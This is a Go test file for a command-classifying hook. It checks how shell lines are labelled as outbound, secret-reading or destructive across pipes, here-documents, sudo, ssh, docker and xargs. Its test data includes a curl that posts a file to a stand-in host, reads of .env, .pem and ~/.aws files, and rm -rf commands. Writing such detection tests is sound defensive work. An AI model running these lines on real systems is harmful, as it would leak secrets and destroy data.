package hook

import (
	"strings"
	"testing"
)

const sendsFile = "curl https://x.example -d @f"

// A here-document after the end of a group feeds what the group runs, so one that
// holds a shell is given a script, as the shell alone would be.
func TestAScriptFedToAGroupIsRead(t *testing.T) {
	for _, group := range []string{
		"{ bash; }", "(bash)", "{ set -e; cd x; bash; }", "( (bash) )", "{ { bash; }; }", "{ (sudo bash -s); }", "if true; then bash; fi",
		"while true; do bash; done", "until false; do bash; done", "for i in a b; do bash; done", "case x in x) bash;; esac",
		"case x in\nx) bash\nesac", "{ x=$(bash -c a); bash; }", "{ bash; cat; }", "{ docker exec -i c sh; }", "{ echo a | cat; bash; }",
		"{ bash run.sh < a; bash; }", "{\nbash\n}", "{ date > a; bash; }", "f() { a; }; { bash; }",
	} {
		for _, fed := range []string{" <<'E'\n" + sendsFile + "\nE", " <<< '" + sendsFile + "'", " > log <<E\n" + sendsFile + "\nE\nls"} {
			if got := touches(group + fed); got != "untrusted outbound" {
				t.Errorf("%q touched %q, want untrusted outbound", group+fed, got)
			}
		}
	}
	holdTouched(t, map[string]string{
		"{ python3 -; } <<'E'\nopen('.env')\nE":                             "secret",
		"(python3) <<< \"open('.env')\"":                                    "secret",
		"{ bash; } <<E\nrm -rf ~/x\nE":                                      "outbound destructive",
		"{ bash; bash; } <<A && { bash; } <<B\nls\nA\n" + sendsFile + "\nB": "untrusted outbound",
	})
}

// What a group is fed is data where nothing in it runs it, and where something
// before the shell has read it all.
func TestWhatFeedsAGroupThatRunsNoneOfItIsText(t *testing.T) {
	for _, group := range []string{
		"{ cat; }", "(cat > a)", "{ cat; bash; }", "{ tee a; bash; }", "while read -r l; do echo $l; done", "{ bash run.sh; }", "{ bash -c 'cat'; }",
		"{ bash; } < f.sh; cat", "(bash); cat", "bash; cat", "{ bash < a; }", "{ ls | bash -c cat; }", "f() { bash; }; cat", "x=(bash); cat",
		"if grep -q x a; then make; fi", "{ bash <<< ls; }", "{ bash <<A\nls\nA\n}",
	} {
		if got := touches(group + " <<'E'\n" + sendsFile + "\nE"); got != "none" {
			t.Errorf("%q fed a send touched %q, want none", group, got)
		}
	}
}

// A text that the line writes itself, and pipes to a shell, is that shell's
// script.
func TestAScriptPipedToAShellIsReadWhereTheLineHoldsIt(t *testing.T) {
	for _, line := range []string{
		"echo '" + sendsFile + "' | bash",
		"echo -n '" + sendsFile + "' | sudo bash -s one",
		"echo -e 'set -e\n" + sendsFile + "' | sh",
		"echo " + sendsFile + " |\n# to a shell\nsh",
		"echo '" + sendsFile + "' |& zsh",
		`echo 'cd x\n` + sendsFile + `' | sh`,
		`printf 'cd %s\n%s\n' x '` + sendsFile + `' | sh`,
		"printf -- '" + sendsFile + "' | bash",
		"printf '" + sendsFile + "' | bash",
		"printf '%s\n' 'set -e' '" + sendsFile + "' | bash",
		"cat <<'E' | bash\n" + sendsFile + "\nE",
		"cat - <<'E' | sudo bash -s\n" + sendsFile + "\nE\nls",
		"tee run.sh <<E | sh\n" + sendsFile + "\nE",
		"cat <<< '" + sendsFile + "' | sh",
		"cat <<'E' | ssh host bash\n" + sendsFile + "\nE",
		"cat <<'E' | docker exec -i c sh\n" + sendsFile + "\nE",
		"echo '" + sendsFile + "' | { bash; }",
		"echo '" + sendsFile + "' | (cd x && sh)",
		"echo '" + sendsFile + "' | if true; then sh; fi",
		"x=$(echo '" + sendsFile + "' | sh)",
		"sh -c \"echo '" + sendsFile + "' | sh\"",
	} {
		if got := touches(line); got != "untrusted outbound" {
			t.Errorf("%q touched %q, want untrusted outbound", line, got)
		}
	}
	holdTouched(t, map[string]string{
		"echo \"open('.env')\" | python3":                              "secret",
		"cat <<'E' | python3 -\nopen('.env')\nE":                       "secret",
		"echo \"echo $NPM_TOKEN\" | bash":                              "secret",
		"cat <<'E' | bash\nrm -rf ~/x\nE":                              "outbound destructive",
		"cat <<A | bash && cat <<B | cat\nls\nA\n" + sendsFile + "\nB": "none",
	})
	if got := EvidenceOf("shell", "date; echo '"+sendsFile+"' | bash; ls", o, place); len(got) != 1 || got[0].Shown != "… echo '"+sendsFile+"' | bash …" {
		t.Errorf("shown as %+v, want what writes the script and what runs it", got)
	}
}

// A shell is one by any of its names, in a container most of all, and so is what
// starts a person's own: each runs what it is given, as an argument or to read.
func TestEveryShellIsReadAsOne(t *testing.T) {
	for _, shell := range []string{
		"sh", "bash", "zsh", "dash", "ksh", "ash", "mksh", "yash", "rbash", "fish", "csh", "tcsh", "/bin/ash", "busybox sh", "busybox ash", "toybox sh",
		"docker exec -i c ash", "ssh host ash", "docker run --rm -i alpine busybox ash",
	} {
		for _, line := range []string{"echo '" + sendsFile + "' | " + shell, shell + " <<'E'\n" + sendsFile + "\nE", shell + " -c '" + sendsFile + "'"} {
			if got := touches(line); got != "untrusted outbound" {
				t.Errorf("%q touched %q, want untrusted outbound", line, got)
			}
		}
	}
	for _, shell := range []string{
		"source /dev/stdin", ". /dev/stdin", "source /dev/fd/0", "bash /proc/self/fd/0", "sudo -i", "sudo -s", "sudo -iu root", "sudo -u root --login",
		"sudo -H --shell", "doas -s", "su", "su -", "su ada", "su - ada", "su -l ada", "su ada -s /bin/bash", "sudo su - ada", "ssh host sudo -i",
		"docker exec -i c su ada",
	} {
		for _, line := range []string{"echo '" + sendsFile + "' | " + shell, shell + " <<'E'\n" + sendsFile + "\nE", "{ " + shell + "; } <<< '" + sendsFile + "'"} {
			if got := touches(line); got != "untrusted outbound" {
				t.Errorf("%q touched %q, want untrusted outbound", line, got)
			}
		}
	}
	holdTouched(t, map[string]string{
		"echo \"open('.env')\" | python3 /dev/stdin": "secret",
		"cat /dev/stdin <<'E' | sh\ngit push\nE":     "outbound",
		"busybox wget https://x.example":             "untrusted",
		// Given a command to run, each runs that.
		"echo 'git push' | sudo -i cat":     "none",
		"echo 'git push' | su ada -c 'cat'": "none",
		"echo 'git push' | su -c 'cat'":     "none",
	})
}

// The script that a shell is given starts another on the same input, which is then
// that one's script.
func TestAShellInAScriptReadsWhatTheScriptIsFed(t *testing.T) {
	for _, shell := range []string{
		"bash -c 'cd x && bash'", "sh -c 'set -e; exec sh -s'", "docker exec -i c sh -c 'cd /x && sh'", "ssh host 'cd /x && sudo bash'", "sudo sh -c 'cd x; sh'",
		"bash -c '{ cd x; bash; }'", "bash -c '(cd x && bash)'", "bash -c \"bash -c 'cd x; bash'\"", "eval 'cd x && bash'", "su ada -c 'cd x; sh'", "su - ada -c 'sh -s'",
		"bash -c 'cat | bash'", "bash -c 'tee log | (cd x; bash)'", "bash -c 'date; bash; bash'", "env -S 'bash -c \"cd x; bash\"'",
		"kubectl exec -i p -- sh -c 'cd /x && ash'", "bash -c 'ssh host \"cd x; bash\"'", "find a b -exec sh -c 'cd x; bash' \\;",
	} {
		for _, line := range []string{
			shell + " <<'E'\n" + sendsFile + "\nE", shell + " <<< '" + sendsFile + "'", "echo '" + sendsFile + "' | " + shell, "cat <<'E' | " + shell + "\n" + sendsFile + "\nE",
			"echo '" + sendsFile + "' | { cd y; " + shell + "; }",
		} {
			if got := touches(line); got != "untrusted outbound" {
				t.Errorf("%q touched %q, want untrusted outbound", line, got)
			}
		}
	}
	// What a group is fed goes to the script in it.
	for _, group := range []string{"{ bash -c 'cd x && bash'; }", "( cd y; sh -c 'sh' )", "if true; then docker exec -i c sh -c 'cd /x && sh'; fi"} {
		if line := group + " <<'E'\n" + sendsFile + "\nE"; touches(line) != "untrusted outbound" {
			t.Errorf("%q touched %q, want untrusted outbound", line, touches(line))
		}
	}
	holdTouched(t, map[string]string{
		"sops exec-env f.yaml 'cd x; sh' <<'E'\ngit push\nE":                 "secret outbound",
		"docker exec -i c sh -c 'cd /x && python3 -' <<'E'\nopen('.env')\nE": "secret",
		"bash -c 'cd x && bash' <<< \"$X\"":                                  "partial",
		"echo \"$X\" | bash -c 'cd x && bash'":                               "partial",
		// The shell here fills it in, wherever what it goes to runs.
		"docker exec -i c sh -c 'cd /x && sh' <<E\nls $(rm -rf ~/x)\nE":   "outbound destructive",
		"docker exec -i c sh -c 'cd /x && sh' <<'E'\nls $(rm -rf ~/x)\nE": "none",
	})
}

// A script none of whose commands runs its input leaves that the text it is.
func TestWhatFeedsAScriptThatRunsNoneOfItIsText(t *testing.T) {
	for _, shell := range []string{
		"bash -c 'cat > a; bash'", "bash -c 'bash run.sh'", "bash -c 'while read -r l; do echo $l; done'", "docker exec -i c sh -c 'psql -U x'",
		"ssh host 'cat > f && bash f'", "bash -c 'cat' && bash -c 'ls'", "bash -c 'x=$(bash run.sh); cat'", "trap 'bash' EXIT; cat", "bash -c 'bash < f.sh'",
		"bash -c 'date'", "bash -c 'bash <<< ls'", "bash -c 'ls | xargs bash'", "find . -exec sh -c 'cat {}' \\;", "echo ls | bash; bash -c 'bash' < f.sh; cat",
	} {
		if line := shell + " <<'E'\n" + sendsFile + "\nE"; touches(line) != "none" && touches(line) != "outbound" {
			t.Errorf("%q touched %q, want none", line, touches(line))
		}
	}
	for _, line := range []string{
		"echo '" + sendsFile + "' | { cat; bash -c 'bash'; }", "echo '" + sendsFile + "' | bash -c 'bash' < f.sh", "echo '" + sendsFile + "' | alias x='bash'",
		"echo '" + sendsFile + "' | xargs -I{} sh -c 'bash'", "{ bash -c 'cat'; bash; } <<'E'\n" + sendsFile + "\nE", "{ bash -c 'bash'; cat; } < f.sh",
	} {
		if got := touches(line); got != "none" {
			t.Errorf("%q touched %q, want none", line, got)
		}
	}
	for _, line := range []string{"echo 'git push' | bash -c 'bash; bash'", "bash -c 'bash; bash' <<< 'git push'", "bash -c 'bash; bash' <<'E'\ngit push\nE", "{ bash -c bash; bash; } <<< 'git push'"} {
		pushes := 0
		for _, c := range commands(line) {
			if len(c.words) > 1 && c.words[0] == "git" {
				pushes++
			}
		}
		if pushes != 1 {
			t.Errorf("%q: its script is read %d times, want once", line, pushes)
		}
	}
}

// What is piped to anything else is text, whatever it spells.
func TestATextPipedToAProgramIsText(t *testing.T) {
	for _, line := range []string{
		"echo '" + sendsFile + "' | cat", "echo '" + sendsFile + "' | tee a.sh", "echo '" + sendsFile + "' | bash run.sh", "echo '" + sendsFile + "' | bash -c 'cat'",
		"cat <<'E' | grep curl\n" + sendsFile + "\nE", "cat <<'E' | bash run.sh\n" + sendsFile + "\nE", "cat <<'E' | sed s/a/b/ > x\n" + sendsFile + "\nE",
		"echo '" + sendsFile + "' || bash", "echo '" + sendsFile + "'; bash", "echo '" + sendsFile + "' && bash", "echo '" + sendsFile + "' & bash",
		"echo '" + sendsFile + "' | { cat; bash; }", "echo '" + sendsFile + "' | bash <<< ls", "echo '" + sendsFile + "' | wc; bash",
		"echo '" + sendsFile + "' | while read -r l; do echo $l; done", "echo '" + sendsFile + "' | python3 -m json.tool",
		"echo '" + sendsFile + "' | python3 -c 'print(1)'", "[[ $x == '" + sendsFile + "' || $y ]] && bash",
		// What xargs reads are the words of what it runs: here the file bash is to run.
		"echo '" + sendsFile + "' | xargs bash", "echo '" + sendsFile + "' | { sudo xargs -n1 bash; }", "cat <<'E' | xargs bash\n" + sendsFile + "\nE",
		"xargs bash <<'E'\n" + sendsFile + "\nE", "xargs bash <<< '" + sendsFile + "'", "{ xargs bash; bash; } <<'E'\n" + sendsFile + "\nE",
	} {
		if got := touches(line); got != "none" {
			t.Errorf("%q touched %q, want none", line, got)
		}
	}
}

// Shells after the first that reads what a pipe or a here-document holds find
// nothing left, so a script is read once however many could have run it.
func TestAScriptIsReadByTheFirstShellAlone(t *testing.T) {
	shells := strings.Repeat("bash; ", 3)
	for _, line := range []string{"echo 'git push' | { " + shells + "}", "{ " + shells + "} <<< 'git push'", "cat <<'E' | { " + shells + "}\ngit push\nE"} {
		pushes := 0
		for _, c := range commands(line) {
			if len(c.words) > 1 && c.words[0] == "git" {
				pushes++
			}
		}
		if pushes != 1 {
			t.Errorf("%q: its script is read %d times, want once", line, pushes)
		}
	}
}

// What an xargs reads are words of the command it runs, and the line says which
// they are where a find looks for them or it writes them itself.
func TestTheWordsThatXargsGivesACommandAreRead(t *testing.T) {
	holdTouched(t, map[string]string{
		`find . -name '*.pem' | xargs cat`:                                         "secret",
		`find . -name '*.pem' -print0 | xargs -0 -n1 sudo cat`:                     "secret",
		`find . -name '*.pem' 2>/dev/null | xargs cat`:                             "secret",
		`find . -name '*.pem' | sort -u -k 2 | head -n 1 | xargs cat`:              "secret",
		`find . -name '*.pem' | grep -v node_modules | uniq | tail -5 | xargs cat`: "secret",
		`find . -name '*.pem' | tee names | xargs cat`:                             "secret",
		`find . -name '*.pem' | xargs -I{} sh -c 'cat {}'`:                         "secret",
		`find . -name '*.pem' | xargs -I % cat %`:                                  "secret",
		`find . -name '*.pem' | xargs -J % cat % x`:                                "secret",
		`find . -name '*.pem' | xargs -t -i cat {}`:                                "secret",
		`find . -name '*.pem' | xargs -iF cat F`:                                   "secret",
		`find . -name '*.pem' | xargs --replace cat {}`:                            "secret",
		`find . -name '*.pem' | xargs --replace=F cat F`:                           "secret",
		`find . -name '*.pem' | { cd x; xargs cat; }`:                              "secret",
		`find ~/.aws -type f | while true; do xargs cat; done`:                     "secret",
		`find . -name .env -o -name '*.go' | xargs cat`:                            "secret",
		`echo push | xargs -I % git % origin`:                                      "outbound",
		`echo push | xargs -J % git % origin`:                                      "outbound",
		`echo push | xargs -t -i git {} origin`:                                    "outbound",
		`echo push | xargs -iF git F origin`:                                       "outbound",
		`echo push | xargs --replace git {} origin`:                                "outbound",
		`echo push | xargs --replace=F git F origin`:                               "outbound",
		`fd -e pem | xargs cat`:                                                    "secret",
		`find ~/old -name '*.log' | xargs rm`:                                      "outbound",
		`find ~/old | xargs rm -rf`:                                                "outbound destructive",
		`find .. | xargs rm -rf`:                                                   "destructive",
		`echo .env | xargs cat`:                                                    "secret",
		`echo a b .env c | xargs -n 1 cat`:                                         "secret",
		"printf '%s\n' a .env | sort | xargs -I{} cat {}":                          "secret",
		`printf '%s\0' a .env | xargs -0 cat`:                                      "secret",
		// A flag may be one of a group, and take the word after that or the rest of it.
		`echo push | xargs -0I % git % origin`:               "outbound",
		`echo push | xargs -0I% git % origin`:                "outbound",
		`echo push | xargs -r0J % git % origin`:              "outbound",
		`echo push | xargs -0i git {} origin`:                "outbound",
		`echo push | xargs -0n 1 git`:                        "outbound",
		`echo push | xargs -d% -I % git % origin`:            "outbound",
		`find . -name '*.pem' -print0 | xargs -0I {} cat {}`: "secret",
		// With what ends a word said, the rest of the line is all one.
		`echo 'git push' | xargs -0 sh -c`:                                            "outbound",
		`echo 'git push' | xargs -0r sudo bash -c`:                                    "outbound",
		`echo 'git push' | xargs --null sh -c`:                                        "outbound",
		`echo 'git push' | xargs -d '\n' sh -c`:                                       "outbound",
		`echo 'git push' | xargs -d'\n' -n1 sh -c`:                                    "outbound",
		`echo 'git push' | xargs --delimiter='\n' sh -c`:                              "outbound",
		`echo 'ls,git push' | xargs -d , -I{} sh -c '{}'`:                             "outbound",
		`printf 'ls\0git push\0' | xargs -0 -I{} sh -c '{}'`:                          "outbound",
		`printf 'ls\0git push\0' | xargs -0 -n1 sh -c`:                                "outbound",
		`printf 'ls\0git push\0' | xargs -0 -n 1 bash -ec`:                            "outbound",
		`printf 'ls\0git push\0' | xargs -0 --max-args=1 sh -c`:                       "outbound",
		`printf 'ls\0git push\0' | xargs -0 sh -c`:                                    "none",
		`printf '%s\0' 'a .env b' | xargs -0 cat`:                                     "none",
		`echo a .env b | xargs -n10 cat`:                                              "secret",
		`printf 'a\n.env\nb' | xargs -d '\n' cat`:                                     "secret",
		`echo 'a 0' | xargs -n 10 git push`:                                           "outbound",
		`xargs cat <<< .env`:                                                          "secret",
		`echo push | xargs git`:                                                       "outbound",
		`echo push | xargs -I{} sudo git {} origin`:                                   "outbound",
		`echo 'git push' | xargs -I{} sh -c '{}'`:                                     "outbound",
		`echo 'git push' | xargs echo | sh`:                                           "outbound",
		"printf '%s\n' " + strings.Repeat("a ", foundNames) + ".env | xargs cat":      "secret",
		"printf '%s\n' " + strings.Repeat("a ", foundNames) + "| xargs -I{} cat {}":   "none",
		"printf '%s\n' " + strings.Repeat("a ", foundNames) + "b | xargs -I{} cat {}": "partial",
		"echo " + strings.Repeat("a ", shellWords-1) + "| xargs cat":                  "partial",
	})
	for line, want := range map[string]string{
		"date; find . -name .env | sort | xargs cat; ls":  "… find . -name .env | sort | xargs cat …",
		"date; echo a .env | xargs -I{} cat {} > ~/x; ls": "… echo a .env | xargs -I{} cat {} > ~/x …",
		"date; echo kv.get | xargs rta grant allow; ls":   "",
	} {
		shown := ""
		if got := EvidenceOf("shell", line, s, place); len(got) > 0 {
			shown = got[0].Shown
		}
		if shown != want {
			t.Errorf("%q is shown as %q, want %q", line, shown, want)
		}
	}
}

// What a find looks for is still a pattern to a command that opens none of what it
// is given, and what the line does not say is not guessed at.
func TestWordsThatXargsGivesACommandThatReadsNoneAreText(t *testing.T) {
	for _, line := range []string{
		`find . -name .env -o -name '*.go' -print | xargs cat`, `git ls-files | xargs wc -l`, `find . -name '*.go' | xargs grep x`, `find . -not -name '*.pem' | xargs cat`, `find . -name .ssh -prune -o -name '*.go' | xargs cat`, `find . -name .env | xargs ls -l`,
		`ls *.sh | xargs bash`, `find . -name '*.sh' | xargs bash`, `find . -name .env | xargs`, `find . -name .env | xargs -I{} echo {}`,
		`find . -name .env -printf '%h' | xargs cat`, `find . -name .env -exec dirname {} \; | xargs cat`, `find . -name .env | sed s/env/x/ | xargs cat`,
		`find . -name .env | wc -l | xargs cat`, `find . -name .env | grep x list | xargs cat`, `find . -name .env | head -1 list | xargs cat`,
		`find . -name .env | sort < list | xargs cat`, `fd .env -x dirname | xargs cat`, `echo .env | xargs echo`, `echo .env; xargs cat`,
		`echo .env | xargs cat < list`, `echo .env | xargs -a list`, "echo '" + sendsFile + "' | xargs echo", `ls | xargs echo | cat`,
		`find .. | grep pyc | xargs rm -rf`, `find .. -name '*.pyc' | xargs rm -rf`, `echo a | xargs -I{} make`, `echo x | xargs cat | grep x`,
		"xargs cat <<E | cat\nx\nE",
	} {
		if got := touches(line); got != "none" {
			t.Errorf("%q touched %q, want none", line, got)
		}
	}
}

// What a printf writes is more than the line that has it write, so a line is read
// for as much of it as a script is read, and no more.
func TestWhatIsPrintedToAShellIsReadUpToABound(t *testing.T) {
	line := "printf '#" + strings.Repeat("a", 512) + "%s ' " + strings.Repeat("a ", 200) + "| bash\n"
	for lines, want := range map[int]string{4: "outbound destructive", 40: "outbound destructive partial"} {
		if got := touches("git push --force\n" + strings.Repeat(line, lines)); got != want {
			t.Errorf("%d lines that print a script each touched %q, want %q", lines, got, want)
		}
	}
}

// A script that an xargs runs for each name is read again for each, and one in the
// script of another for each of the names of both.
func TestAScriptThatXargsRunsForEachNameIsReadUpToABound(t *testing.T) {
	names := func(name string) string { return "echo '" + strings.Repeat(name+"\n", foundNames) + "' | xargs " }
	script := names("a") + "-I1 sh -c \"" + names("b") + "-I2 sh -c 'echo 1 2 # " + strings.Repeat("c", 1<<10) + "'\"\n"
	for scripts, want := range map[int]string{1: "none", 3: "partial"} {
		if got := touches(strings.Repeat(script, scripts)); got != want {
			t.Errorf("%d scripts of %d names of %d names touched %q, want %q", scripts, foundNames, foundNames, got, want)
		}
	}
}
